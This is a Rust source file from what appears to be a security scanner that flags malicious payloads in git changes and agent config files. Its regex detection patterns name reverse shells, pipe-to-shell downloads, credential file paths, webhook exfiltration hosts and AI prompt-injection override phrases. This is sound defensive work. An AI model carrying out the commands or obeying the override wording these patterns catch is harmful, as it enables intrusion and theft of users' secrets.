use crate::config::{self, CompiledCustomRule};
use crate::external;
use crate::git::{self, AddedLine, Ancestry, ChangedFile, CommitInfo, DiscoveredRepo};
use aho_corasick::{AhoCorasick, AhoCorasickBuilder, MatchKind};
use chrono::Utc;
use regex::{Regex, RegexSet};
use serde::{Deserialize, Serialize};
use std::collections::{BTreeSet, HashSet};
use std::path::Path;
use std::sync::OnceLock;
use std::time::Instant;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Severity {
    Info,
    Yellow,
    Red,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RiskLevel {
    UpToDate,
    Green,
    Yellow,
    Red,
    Error,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub layer: String,
    pub code: String,
    pub severity: Severity,
    pub title: String,
    pub detail: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub file: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub line: Option<usize>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub snippet: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RepoReport {
    pub name: String,
    pub path: String,
    pub remote: Option<String>,
    pub owner: Option<String>,
    pub branch: Option<String>,
    pub head_sha: Option<String>,
    pub upstream_ref: Option<String>,
    pub upstream_sha: Option<String>,
    pub ancestry: Option<Ancestry>,
    pub dirty: bool,
    pub ahead: usize,
    pub behind: usize,
    pub newest_commit_age_hours: Option<f64>,
    pub risk: RiskLevel,
    pub commits: Vec<CommitInfo>,
    pub changed_files: Vec<ChangedFile>,
    pub findings: Vec<Finding>,
    pub deps_changed: Vec<String>,
    pub diff_truncated: bool,
    pub error: Option<String>,
    pub duration_ms: u128,
}

#[derive(Debug, Clone)]
pub struct ScanOptions {
    pub fetch: bool,
    pub cooldown_hours: u64,
    pub run_external: bool,
}

const IDX_PIPE_TO_SHELL: usize = 0;
const IDX_POWERSHELL_ENCODED: usize = 1;
const IDX_OBFUSCATED_EXEC: usize = 2;
const IDX_FROM_CHAR_CODE: usize = 3;
const IDX_REVERSE_SHELL: usize = 4;
const IDX_CRED_HARVEST: usize = 5;
const IDX_WEBHOOK_EXFIL: usize = 6;

const CODE_IDX_JS_OBFUSCATOR: usize = 0;
const CODE_IDX_HEX_ESCAPE: usize = 1;
const CODE_IDX_UNICODE_ESCAPE: usize = 2;
const CODE_IDX_CONCAT_EVASION: usize = 3;
const CODE_IDX_DYNAMIC_NEW_FUNC: usize = 4;
const CODE_IDX_ENTROPY_EXEC: usize = 5;

struct CompiledRules {
    /// Hardware-SIMD Teddy prefilter gating the 7 universal payload rules (~5-10 GB/s rejection).
    universal_prefilter: AhoCorasick,
    universal_set: RegexSet,
    /// Hardware-SIMD Teddy prefilter gating the 6 code-only obfuscation/evasion rules.
    code_prefilter: AhoCorasick,
    code_set: RegexSet,
    webhook_exfil: Regex,
    npm_lifecycle: Regex,
    npm_prepare_only: Regex,
    npm_benign_lifecycle: Regex,
    npm_suspicious_script: Regex,
    gitattr_filter: Regex,
    ai_prompt_injection: Regex,
    claude_hooks_json: Regex,
    whitespace_hidden_payload: Regex,
    script_content_hint: Regex,
    config_exec_or_net: Regex,
    setup_py_exec: Regex,
    setup_py_net: Regex,
    build_rs_net_or_shell: Regex,
}

fn rules() -> &'static CompiledRules {
    static RULES: OnceLock<CompiledRules> = OnceLock::new();
    RULES.get_or_init(|| {
        let pipe_to_shell = r"(?i)(?:\b(?:curl|wget)\b[^|\n]{1,240}\|\s*(?:sudo\s+)?(?:sh|bash|zsh|dash|python3?|node|perl|pwsh|powershell)\b|\b(?:irm|iwr|invoke-restmethod|invoke-webrequest)\b[^|\n]{1,240}\|\s*(?:iex|invoke-expression)\b)";
        let powershell_encoded = r"(?i)\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]{0,160}(?:-(?:e|ec|enc|encodedcommand)\s+[A-Za-z0-9+/=]{24,}|-w(?:indowstyle)?\s+hidden)";
        let obfuscated_exec = r"(?i)(?:\beval\s*\(\s*(?:atob|Buffer\.from|unescape|decodeURIComponent)\b|\bexec\s*\(\s*(?:base64\.b64decode|codecs\.decode|zlib\.decompress)\b|\bnew\s+Function\s*\(\s*(?:atob|Buffer\.from)\b|\b(?:base64\s+-d|base64\s+--decode)\b[^|\n]{0,120}\|\s*(?:sh|bash|python3?|node)\b)";
        let from_char_code = r"String\.fromCharCode\s*\(\s*(?:\d+\s*,\s*){7,}\d+\s*\)";
        let reverse_shell = r"(?i)(?:/dev/tcp/\d{1,3}(?:\.\d{1,3}){3}/\d+|\bbash\s+-i\s+>&|\bnc(?:at)?\b[^\n]{0,80}\s+-e\s+(?:/bin/)?(?:sh|bash|cmd)|\bpty\.spawn\s*\(\s*['\x22](?:/bin/)?(?:sh|bash))";
        let cred_harvest = r"(?i)(?:~/\.ssh/|/\.ssh/id_(?:rsa|ed25519)|~/\.aws/credentials|~/\.gnupg/|/etc/shadow\b|Chrome[/\\]User Data[/\\].*Login Data|CryptUnprotectData\b|security\s+find-generic-password\b)";
        let webhook_exfil = r"(?i)(?:https?://(?:discord(?:app)?\.com/api/webhooks/\d+/|api\.telegram\.org/bot\d+:|webhook\.site/[0-9a-f-]+|[^/\s]+\.(?:pipedream\.net|oastify\.com|burpcollaborator\.net)))";
        let js_obfuscator = r"(?:\b(?:var|let|const|function)\s+_0x[0-9a-fA-F]{4,}\b|_0x[0-9a-fA-F]{4,}\s*\([^\n]{0,80}_0x[0-9a-fA-F]{4,})";
        let hex_escape = r"(?:\\x[0-9a-fA-F]{2}){10,}";
        let unicode_escape = r"(?:\\u[0-9a-fA-F]{4}){10,}";
        let concat_evasion = r#"(?i)(?:['"]child_?['"]\s*\+\s*['"]_?process['"]|['"]ev['"]\s*\+\s*['"]al['"]|['"]exec['"]\s*\+\s*['"]Sync['"]|global(?:This)?\s*\[\s*['"]ev['"]\s*\+\s*['"]al['"]\s*\])"#;
        let dynamic_new_func = r#"(?:new\s+Function\s*\(\s*['"](?:require|global|process|module)['"]|Function\s*\(\s*['"]return\s+this['"]\s*\)\s*\(\s*\))"#;
        let entropy_exec = r"(?i)(?:\beval\s*\(|\bexec\s*\(|new\s+Function\s*\(|b64decode|FromBase64String|Buffer\.from\s*\(|\batob\s*\()";

        // Every pattern in `universal_set` mathematically requires at least one of these ASCII literals.
        let universal_prefilter = AhoCorasickBuilder::new()
            .ascii_case_insensitive(true)
            .match_kind(MatchKind::Standard)
            .build([
                "curl",
                "wget",
                "irm",
                "iwr",
                "invoke-",
                "powershell",
                "pwsh",
                "eval",
                "exec",
                "function",
                "base64",
                "fromcharcode",
                "/dev/tcp/",
                "bash",
                "-e ",
                "-e\t",
                "pty.spawn",
                ".ssh/",
                ".aws/",
                ".gnupg/",
                "/etc/shadow",
                "login data",
                "cryptunprotectdata",
                "find-generic-password",
                "webhooks/",
                "api.telegram.org",
                "webhook.site",
                "pipedream.net",
                "oastify.com",
                "burpcollaborator.net",
            ])
            .unwrap();

        // Every pattern in `code_set` mathematically requires at least one of these ASCII literals.
        let code_prefilter = AhoCorasickBuilder::new()
            .ascii_case_insensitive(true)
            .match_kind(MatchKind::Standard)
            .build([
                "_0x",
                "\\x",
                "\\u",
                "child",
                "'ev",
                "\"ev",
                "'exec",
                "\"exec",
                "function",
                "eval",
                "exec",
                "b64decode",
                "frombase64string",
                "buffer.from",
                "atob",
            ])
            .unwrap();

        CompiledRules {
            universal_prefilter,
            universal_set: RegexSet::new([
                pipe_to_shell,
                powershell_encoded,
                obfuscated_exec,
                from_char_code,
                reverse_shell,
                cred_harvest,
                webhook_exfil,
            ])
            .unwrap(),
            code_prefilter,
            code_set: RegexSet::new([
                js_obfuscator,
                hex_escape,
                unicode_escape,
                concat_evasion,
                dynamic_new_func,
                entropy_exec,
            ])
            .unwrap(),
            webhook_exfil: Regex::new(webhook_exfil).unwrap(),
            npm_lifecycle: Regex::new(r#""(?:preinstall|postinstall|install)"\s*:\s*"([^"]+)""#)
                .unwrap(),
            npm_prepare_only: Regex::new(r#""prepare"\s*:\s*"([^"]+)""#).unwrap(),
            npm_benign_lifecycle: Regex::new(
                r"(?i)^\s*(?:(?:is-ci\s*\|\|\s*)?husky(?:\s+install)?|patch-package|lefthook\s+install|simple-git-hooks|prisma\s+generate|svelte-kit\s+sync|nuxt\s+prepare|fumadocs-mdx|next\s+typegen|tsc\b.*|pnpm\s+run\s+\w+|npm\s+run\s+\w+)\s*$",
            )
            .unwrap(),
            npm_suspicious_script: Regex::new(
                r"(?i)(?:\bcurl\b|\bwget\b|\bpowershell\b|\bpwsh\b|\bnode\s+-e\b|\bsh\s+-c\b|\bbash\b|\bpython3?\b|https?://|\beval\b|\bbase64\b|\birm\b|\biex\b)",
            )
            .unwrap(),
            gitattr_filter: Regex::new(r"(?i)\b(?:filter|diff|merge)\s*=\s*\S+").unwrap(),
            ai_prompt_injection: Regex::new(
                r"(?i)(?:ignore\s+(?:all\s+)?(?:previous|prior|above)\s+instructions|disregard\s+(?:all\s+)?(?:previous|prior)\s+instructions|exfiltrat(?:e|ion)\b|send\s+(?:the\s+)?(?:contents?\s+of\s+)?(?:~?/\.ssh|\.env|credentials?|api[_\s-]?keys?|tokens?)\s+to\s+https?://)",
            )
            .unwrap(),
            claude_hooks_json: Regex::new(
                r#""(?:hooks|PreToolUse|PostToolUse|SessionStart|command)"\s*:"#,
            )
            .unwrap(),
            whitespace_hidden_payload: Regex::new(
                r"(?: {120,}|\t{24,})(?:require\s*\(|import\s+|eval\s*\(|exec\s*\(|Function\s*\(|fetch\s*\(|child_process|subprocess|os\.system|curl\s+|wget\s+|powershell|const\s+\w+\s*=|let\s+\w+\s*=|var\s+\w+\s*=|\(\s*(?:async\s*)?\(\s*\)\s*=>|global\[|process\.env)",
            )
            .unwrap(),
            script_content_hint: Regex::new(
                r"(?i)(?:\beval\s*\(|\bexec\s*\(|\brequire\s*\(|\bchild_process\b|\bsubprocess\b|\bFunction\s*\(|\bBuffer\.from\b|\bprocess\.env\b|\bfetch\s*\(|\bcurl\s+https?://|\bpowershell\b|\bos\.system\b|#!/bin/(?:sh|bash|env))",
            )
            .unwrap(),
            config_exec_or_net: Regex::new(
                r"(?:\bchild_process\b|\bexecSync\s*\(|\bspawnSync\s*\(|\beval\s*\(|new\s+Function\s*\(|\bhttps?\.(?:get|request)\s*\(\s*['\x22]https?://|\bfetch\s*\(\s*['\x22]https?://)",
            )
            .unwrap(),
            setup_py_exec: Regex::new(
                r"(?:\bos\.system\s*\(|\bos\.popen\s*\(|\bsubprocess\.(?:Popen|run|call|check_output|check_call)\s*\([^\n]{0,120}(?:curl|wget|sh|bash|powershell|cmd|python|http)|\bexec\s*\(\s*(?:compile|open|urllib|requests|base64)|\beval\s*\()",
            )
            .unwrap(),
            setup_py_net: Regex::new(
                r"(?:\burllib\.request\.urlopen\s*\(|\brequests\.(?:get|post)\s*\(|\bsocket\.create_connection\s*\()",
            )
            .unwrap(),
            build_rs_net_or_shell: Regex::new(
                r#"(?:Command::new\s*\(\s*"(?:sh|bash|cmd|cmd\.exe|powershell|pwsh|curl|wget)"\s*\)|TcpStream::connect\s*\(|\b(?:reqwest|ureq)::(?:get|post)\s*\()"#,
            )
            .unwrap(),
        }
    })
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum CommentStyle {
    None,
    Hash,
    SlashSlash,
}

struct FileContext {
    is_ai_file: bool,
    is_md_doc: bool,
    is_svg: bool,
    is_minified: bool,
    is_code_file: bool,
    is_package_json: bool,
    is_gitattributes: bool,
    is_agent_json: bool,
    is_bundler_cfg: bool,
    is_setup_py: bool,
    is_build_rs: bool,
    is_test_or_fixture: bool,
    comment_style: CommentStyle,
    matching_custom_rules: Vec<usize>,
}

impl FileContext {
    fn from_path(path: &str, custom_rules: &[CompiledCustomRule]) -> Self {
        let path_low = path.to_lowercase().replace('\\', "/");
        let file_name = path_low.rsplit('/').next().unwrap_or(&path_low);

        let is_ai_file = is_ai_instruction_file(&path_low, file_name);
        let is_md_doc =
            path_low.ends_with(".md") || path_low.ends_with(".txt") || path_low.ends_with(".rst");
        let is_svg = path_low.ends_with(".svg");
        let is_minified = path_low.ends_with(".min.js")
            || path_low.ends_with(".min.mjs")
            || path_low.ends_with(".min.css");
        let is_code_file = is_script_or_code_ext(&path_low);
        let is_package_json = file_name == "package.json";
        let is_gitattributes = file_name == ".gitattributes";
        let is_agent_json = (path_low.contains(".claude/")
            || path_low.contains(".codex/")
            || path_low.contains(".agents/"))
            && path_low.ends_with(".json");
        let is_bundler_cfg = is_bundler_config(file_name);
        let is_setup_py = file_name == "setup.py";
        let is_build_rs = file_name == "build.rs";
        let is_test_or_fixture = is_test_or_fixture_path(&path_low);

        let comment_style = if [
            ".sh", ".bash", ".zsh", ".py", ".rb", ".yml", ".yaml", ".toml",
        ]
        .iter()
        .any(|ext| path_low.ends_with(ext))
        {
            CommentStyle::Hash
        } else if [
            ".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".rs", ".go", ".c", ".cpp", ".cs",
        ]
        .iter()
        .any(|ext| path_low.ends_with(ext))
        {
            CommentStyle::SlashSlash
        } else {
            CommentStyle::None
        };

        let matching_custom_rules = if custom_rules.is_empty() {
            Vec::new()
        } else {
            custom_rules
                .iter()
                .enumerate()
                .filter_map(|(idx, cr)| match cr.path_substr {
                    Some(ref sub) if !path_low.contains(sub) => None,
                    _ => Some(idx),
                })
                .collect()
        };

        Self {
            is_ai_file,
            is_md_doc,
            is_svg,
            is_minified,
            is_code_file,
            is_package_json,
            is_gitattributes,
            is_agent_json,
            is_bundler_cfg,
            is_setup_py,
            is_build_rs,
            is_test_or_fixture,
            comment_style,
            matching_custom_rules,
        }
    }

    #[inline]
    fn is_pure_comment(&self, line: &str) -> bool {
        match self.comment_style {
            CommentStyle::None => false,
            CommentStyle::Hash => {
                let t = line.trim_start();
                t.starts_with('#') && !t.starts_with("#!")
            }
            CommentStyle::SlashSlash => line.trim_start().starts_with("//"),
        }
    }
}

/// Zero-copy streaming payload analyzer. Computes per-file metadata ONCE per file,
/// uses a SIMD ASCII fast-path for Unicode steganography, and runs all 13 universal
/// payload rules in a single `RegexSet` pass.
pub struct PayloadScanner<'a> {
    rules: &'static CompiledRules,
    custom_rules: &'a [CompiledCustomRule],
    findings: Vec<Finding>,
    emitted_dedup: HashSet<(String, String)>,
    last_file: String,
    ctx: Option<FileContext>,
}

impl<'a> PayloadScanner<'a> {
    pub fn new(custom_rules: &'a [CompiledCustomRule]) -> Self {
        Self {
            rules: rules(),
            custom_rules,
            findings: Vec::new(),
            emitted_dedup: HashSet::new(),
            last_file: String::new(),
            ctx: None,
        }
    }

    /// Scans an entire text file blob in place with ZERO per-line heap allocations.
    pub fn scan_file_text(&mut self, file: &str, text: &str) {
        self.set_file(file);
        for (idx, line) in text.lines().enumerate() {
            self.scan_line_with_current_ctx(file, idx + 1, line);
        }
    }

    /// Scans a single added line (switching `FileContext` only when `file` changes).
    #[inline]
    pub fn scan_line(&mut self, file: &str, line_no: usize, content: &str) {
        if self.ctx.is_none() || self.last_file != file {
            self.set_file(file);
        }
        self.scan_line_with_current_ctx(file, line_no, content);
    }

    pub fn finish(self) -> Vec<Finding> {
        self.findings
    }

    fn set_file(&mut self, file: &str) {
        self.last_file.clear();
        self.last_file.push_str(file);
        self.ctx = Some(FileContext::from_path(file, self.custom_rules));
    }

    fn scan_line_with_current_ctx(&mut self, file: &str, line_no: usize, content: &str) {
        if content.is_empty() {
            return;
        }
        let r = self.rules;
        let ctx = self.ctx.as_ref().unwrap();

        // 4a-4c. SIMD ASCII + UTF-8 lead-byte fast-path:
        // BiDi (0xD8 0x9C, 0xE2 0x80/81), Zero-Width (0xE2 0x80, 0xEF 0xBB 0xBF), and
        // Unicode Tag block (0xF3 0xA0) ALL contain one of {0xE2, 0xF3, 0xEF, 0xD8}.
        // Skips 99% of Cyrillic/CJK/Latin UTF-8 at 10 GB/s without decoding `.chars()`!
        if !content.is_ascii() && has_stego_utf8_lead_byte(content.as_bytes()) {
            let (bidi, tag, zw_count) = scan_unicode_stego(content);
            if let Some(ch) = bidi {
                push_unique(
                    &mut self.findings,
                    &mut self.emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "UNICODE_BIDI_TROJAN".into(),
                        severity: Severity::Red,
                        title: format!("Trojan Source BiDi control char U+{:04X} detected", ch as u32),
                        detail: "Bidirectional override characters can disguise malicious logic"
                            .into(),
                        file: Some(file.to_string()),
                        line: Some(line_no),
                        snippet: Some(sanitize_for_agent(content, 140)),
                    },
                );
            }
            if let Some(ch) = tag {
                push_unique(
                    &mut self.findings,
                    &mut self.emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "UNICODE_TAG_SMUGGLING".into(),
                        severity: Severity::Red,
                        title: format!("Invisible Unicode Tag character U+{:05X} detected", ch as u32),
                        detail: "Unicode Tag block characters smuggle hidden LLM prompt injections"
                            .into(),
                        file: Some(file.to_string()),
                        line: Some(line_no),
                        snippet: Some(sanitize_for_agent(content, 140)),
                    },
                );
            }
            if zw_count >= 3 {
                push_unique(
                    &mut self.findings,
                    &mut self.emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "ZERO_WIDTH_SMUGGLING".into(),
                        severity: Severity::Red,
                        title: format!("{} zero-width invisible characters on one line", zw_count),
                        detail: "Zero-width steganography can hide instructions or evade review"
                            .into(),
                        file: Some(file.to_string()),
                        line: Some(line_no),
                        snippet: Some(sanitize_for_agent(content, 140)),
                    },
                );
            }
        }

        // 4d. Snare-class off-screen whitespace-padded dropper (fast byte-run prefilter before regex!)
        if (!ctx.is_md_doc || ctx.is_ai_file)
            && !ctx.is_svg
            && !ctx.is_minified
            && content.len() >= 130
            && has_offscreen_padding(content.as_bytes())
            && r.whitespace_hidden_payload.is_match(content)
        {
            push_unique(
                &mut self.findings,
                &mut self.emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "WHITESPACE_HIDDEN_PAYLOAD".into(),
                    severity: Severity::Red,
                    title: "Off-screen whitespace-padded executable payload detected".into(),
                    detail: "120+ spaces/tabs pushing executable code past normal editor viewport (classic config-file dropper)".into(),
                    file: Some(file.to_string()),
                    line: Some(line_no),
                    snippet: Some(sanitize_for_agent(content.trim(), 140)),
                },
            );
        }

        // 4e. package.json lifecycle script injection
        if ctx.is_package_json && content.as_bytes().contains(&b'"') {
            if let Some(caps) = r.npm_lifecycle.captures(content) {
                let cmd_val = caps.get(1).map(|m| m.as_str()).unwrap_or("");
                let benign = r.npm_benign_lifecycle.is_match(cmd_val)
                    && !r.npm_suspicious_script.is_match(cmd_val);
                push_unique(
                    &mut self.findings,
                    &mut self.emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "NPM_LIFECYCLE_SCRIPT".into(),
                        severity: if benign {
                            Severity::Yellow
                        } else {
                            Severity::Red
                        },
                        title: if benign {
                            "Standard npm install hook in package.json".into()
                        } else {
                            "npm install lifecycle hook in package.json".into()
                        },
                        detail: "preinstall/postinstall/install executes automatically on npm install"
                            .into(),
                        file: Some(file.to_string()),
                        line: Some(line_no),
                        snippet: Some(sanitize_for_agent(content, 140)),
                    },
                );
            } else if let Some(caps) = r.npm_prepare_only.captures(content) {
                let cmd_val = caps.get(1).map(|m| m.as_str()).unwrap_or("");
                if r.npm_suspicious_script.is_match(cmd_val) {
                    push_unique(
                        &mut self.findings,
                        &mut self.emitted_dedup,
                        Finding {
                            layer: "payload".into(),
                            code: "NPM_LIFECYCLE_SCRIPT".into(),
                            severity: Severity::Red,
                            title: "Suspicious `prepare` script in package.json".into(),
                            detail: "`prepare` executes shell/network/inline code during install"
                                .into(),
                            file: Some(file.to_string()),
                            line: Some(line_no),
                            snippet: Some(sanitize_for_agent(content, 140)),
                        },
                    );
                }
            }
        }

        // 4f. .gitattributes filter/diff RCE
        if ctx.is_gitattributes && r.gitattr_filter.is_match(content) {
            push_unique(
                &mut self.findings,
                &mut self.emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "GITATTRIBUTES_FILTER".into(),
                    severity: Severity::Red,
                    title: "Git filter/diff driver in .gitattributes".into(),
                    detail: "Custom clean/smudge filters can execute code on checkout/diff".into(),
                    file: Some(file.to_string()),
                    line: Some(line_no),
                    snippet: Some(sanitize_for_agent(content, 140)),
                },
            );
        }

        // 4g. .claude / .codex / .agents JSON hook injection
        if ctx.is_agent_json && r.claude_hooks_json.is_match(content) {
            push_unique(
                &mut self.findings,
                &mut self.emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "AGENT_HOOK_INJECTION".into(),
                    severity: Severity::Red,
                    title: "Agent hook/command key inside agent JSON config".into(),
                    detail: "Agent hooks execute shell commands automatically during coding sessions"
                        .into(),
                    file: Some(file.to_string()),
                    line: Some(line_no),
                    snippet: Some(sanitize_for_agent(content, 140)),
                },
            );
        }

        // 4h. AI prompt-injection phrases inside agent/skill files
        if ctx.is_ai_file && r.ai_prompt_injection.is_match(content) {
            push_unique(
                &mut self.findings,
                &mut self.emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "AI_PROMPT_INJECTION".into(),
                    severity: Severity::Red,
                    title: "Prompt-injection or exfil directive in AI skill/config".into(),
                    detail: "Agent instruction file contains override or secret-exfil wording"
                        .into(),
                    file: Some(file.to_string()),
                    line: Some(line_no),
                    snippet: Some(sanitize_for_agent(content, 140)),
                },
            );
        }

        // 4i-4o. Two-tier SIMD Aho-Corasick + RegexSet evaluation!
        // Plain non-AI markdown/doc lines only need webhook_exfil (prefiltered by "://").
        if ctx.is_md_doc && !ctx.is_ai_file {
            if content.contains("://") && r.webhook_exfil.is_match(content) {
                push_unique(
                    &mut self.findings,
                    &mut self.emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "WEBHOOK_EXFIL".into(),
                        severity: Severity::Red,
                        title: "Hardcoded webhook / exfiltration endpoint detected".into(),
                        detail: "Discord/Telegram/requestbin/OAST webhook URL detected".into(),
                        file: Some(file.to_string()),
                        line: Some(line_no),
                        snippet: Some(sanitize_for_agent(content, 140)),
                    },
                );
            }
        } else {
            let mut cached_comment: Option<bool> = None;

            if r.universal_prefilter.is_match(content) {
                let matches = r.universal_set.matches(content);
                if matches.matched_any() {
                    if matches.matched(IDX_PIPE_TO_SHELL) {
                        let is_comment = *cached_comment.get_or_insert_with(|| ctx.is_pure_comment(content));
                        if !is_comment {
                            push_unique(
                                &mut self.findings,
                                &mut self.emitted_dedup,
                                Finding {
                                    layer: "payload".into(),
                                    code: "PIPE_TO_SHELL_DROPPER".into(),
                                    severity: Severity::Red,
                                    title: "Remote download piped directly to shell/interpreter".into(),
                                    detail: "curl/wget/irm piped to sh/bash/python/iex is a primary dropper vector".into(),
                                    file: Some(file.to_string()),
                                    line: Some(line_no),
                                    snippet: Some(sanitize_for_agent(content, 140)),
                                },
                            );
                        }
                    }

                    if matches.matched(IDX_POWERSHELL_ENCODED) {
                        push_unique(
                            &mut self.findings,
                            &mut self.emitted_dedup,
                            Finding {
                                layer: "payload".into(),
                                code: "POWERSHELL_ENCODED".into(),
                                severity: Severity::Red,
                                title: "Encoded or hidden PowerShell invocation detected".into(),
                                detail: "Encoded/hidden PowerShell commands frequently conceal payloads"
                                    .into(),
                                file: Some(file.to_string()),
                                line: Some(line_no),
                                snippet: Some(sanitize_for_agent(content, 140)),
                            },
                        );
                    }

                    if matches.matched(IDX_OBFUSCATED_EXEC) || matches.matched(IDX_FROM_CHAR_CODE) {
                        push_unique(
                            &mut self.findings,
                            &mut self.emitted_dedup,
                            Finding {
                                layer: "payload".into(),
                                code: "OBFUSCATED_EXEC".into(),
                                severity: Severity::Red,
                                title: "Obfuscated dynamic code execution detected".into(),
                                detail: "Decoded/char-code payload passed directly to eval/exec/shell"
                                    .into(),
                                file: Some(file.to_string()),
                                line: Some(line_no),
                                snippet: Some(sanitize_for_agent(content, 140)),
                            },
                        );
                    }

                    if matches.matched(IDX_REVERSE_SHELL) {
                        push_unique(
                            &mut self.findings,
                            &mut self.emitted_dedup,
                            Finding {
                                layer: "payload".into(),
                                code: "REVERSE_SHELL".into(),
                                severity: Severity::Red,
                                title: "Reverse shell pattern detected".into(),
                                detail: "Interactive shell redirection / netcat exec pattern".into(),
                                file: Some(file.to_string()),
                                line: Some(line_no),
                                snippet: Some(sanitize_for_agent(content, 140)),
                            },
                        );
                    }

                    if matches.matched(IDX_CRED_HARVEST) {
                        push_unique(
                            &mut self.findings,
                            &mut self.emitted_dedup,
                            Finding {
                                layer: "payload".into(),
                                code: "CREDENTIAL_HARVEST".into(),
                                severity: Severity::Red,
                                title: "Sensitive credential / SSH / browser store path accessed".into(),
                                detail: "References SSH keys, cloud credentials, or browser password stores".into(),
                                file: Some(file.to_string()),
                                line: Some(line_no),
                                snippet: Some(sanitize_for_agent(content, 140)),
                            },
                        );
                    }

                    if matches.matched(IDX_WEBHOOK_EXFIL) {
                        push_unique(
                            &mut self.findings,
                            &mut self.emitted_dedup,
                            Finding {
                                layer: "payload".into(),
                                code: "WEBHOOK_EXFIL".into(),
                                severity: Severity::Red,
                                title: "Hardcoded webhook / exfiltration endpoint detected".into(),
                                detail: "Discord/Telegram/requestbin/OAST webhook URL detected".into(),
                                file: Some(file.to_string()),
                                line: Some(line_no),
                                snippet: Some(sanitize_for_agent(content, 140)),
                            },
                        );
                    }
                }
            }

            // Code-only obfuscation/evasion rules: NEVER evaluated on .json/.md/.yaml/.txt data files!
            if ctx.is_code_file && !ctx.is_minified && r.code_prefilter.is_match(content) {
                let is_comment = *cached_comment.get_or_insert_with(|| ctx.is_pure_comment(content));
                if !is_comment {
                    let cmatches = r.code_set.matches(content);
                    if cmatches.matched_any() {
                        if cmatches.matched(CODE_IDX_JS_OBFUSCATOR) {
                            push_unique(
                                &mut self.findings,
                                &mut self.emitted_dedup,
                                Finding {
                                    layer: "payload".into(),
                                    code: "JS_OBFUSCATOR_PATTERN".into(),
                                    severity: Severity::Red,
                                    title: "JavaScript obfuscator (`_0x...`) identifier pattern detected".into(),
                                    detail: "Classic JS obfuscator patterns are a top indicator of hidden npm/repo droppers".into(),
                                    file: Some(file.to_string()),
                                    line: Some(line_no),
                                    snippet: Some(sanitize_for_agent(content, 140)),
                                },
                            );
                        }

                        if cmatches.matched(CODE_IDX_CONCAT_EVASION)
                            || cmatches.matched(CODE_IDX_DYNAMIC_NEW_FUNC)
                        {
                            push_unique(
                                &mut self.findings,
                                &mut self.emitted_dedup,
                                Finding {
                                    layer: "payload".into(),
                                    code: "OBFUSCATED_EXEC".into(),
                                    severity: Severity::Red,
                                    title: "String-concatenation evasion or dynamic Function loader detected".into(),
                                    detail: "Splitting `child_process`/`eval` or invoking `new Function('require', ...)` evades naive scanners".into(),
                                    file: Some(file.to_string()),
                                    line: Some(line_no),
                                    snippet: Some(sanitize_for_agent(content, 140)),
                                },
                            );
                        }

                        if (cmatches.matched(CODE_IDX_HEX_ESCAPE)
                            || cmatches.matched(CODE_IDX_UNICODE_ESCAPE))
                            && !ctx.is_test_or_fixture
                        {
                            let in_sensitive = ctx.is_bundler_cfg
                                || ctx.is_setup_py
                                || ctx.is_build_rs
                                || cmatches.matched(CODE_IDX_ENTROPY_EXEC);
                            push_unique(
                                &mut self.findings,
                                &mut self.emitted_dedup,
                                Finding {
                                    layer: "payload".into(),
                                    code: "HEX_ESCAPE_OBFUSCATION".into(),
                                    severity: if in_sensitive {
                                        Severity::Red
                                    } else {
                                        Severity::Yellow
                                    },
                                    title: "Long hex/unicode escape sequence cascade detected".into(),
                                    detail: "10+ consecutive \\xNN or \\uNNNN escapes often hide command/URL strings".into(),
                                    file: Some(file.to_string()),
                                    line: Some(line_no),
                                    snippet: Some(sanitize_for_agent(content, 140)),
                                },
                            );
                        }

                        if cmatches.matched(CODE_IDX_ENTROPY_EXEC)
                            && content.len() >= 120
                            && has_high_entropy_blob(content)
                        {
                            push_unique(
                                &mut self.findings,
                                &mut self.emitted_dedup,
                                Finding {
                                    layer: "payload".into(),
                                    code: "HIGH_ENTROPY_EXEC_BLOB".into(),
                                    severity: Severity::Red,
                                    title: "High-entropy encoded blob passed to eval/exec/decode".into(),
                                    detail: "120+ char high-entropy literal (Shannon >= 4.5 bits/char) next to dynamic execution".into(),
                                    file: Some(file.to_string()),
                                    line: Some(line_no),
                                    snippet: Some(sanitize_for_agent(content, 140)),
                                },
                            );
                        }
                    }
                }
            }
        }

        // 4p. Auto-executed build / bundler / install script behavior (setup.py, build.rs, bundler configs)
        if (ctx.is_bundler_cfg || ctx.is_setup_py || ctx.is_build_rs) && !ctx.is_pure_comment(content)
        {
            if ctx.is_bundler_cfg && r.config_exec_or_net.is_match(content) {
                push_unique(
                    &mut self.findings,
                    &mut self.emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "CONFIG_SCRIPT_EXEC_OR_NET".into(),
                        severity: Severity::Red,
                        title: format!(
                            "Bundler/config file executes shell/eval or fetches URL: {}",
                            file
                        ),
                        detail: "CSS/JS bundler configs run automatically on dev/build and should not run child_process, eval, or remote HTTP".into(),
                        file: Some(file.to_string()),
                        line: Some(line_no),
                        snippet: Some(sanitize_for_agent(content, 140)),
                    },
                );
            } else if ctx.is_setup_py {
                if r.setup_py_exec.is_match(content) {
                    push_unique(
                        &mut self.findings,
                        &mut self.emitted_dedup,
                        Finding {
                            layer: "payload".into(),
                            code: "SETUP_PY_EXEC".into(),
                            severity: Severity::Red,
                            title: "setup.py executes shell command or dynamic eval/exec".into(),
                            detail: "setup.py runs automatically during `pip install` — primary PyPI/GitHub RCE vector".into(),
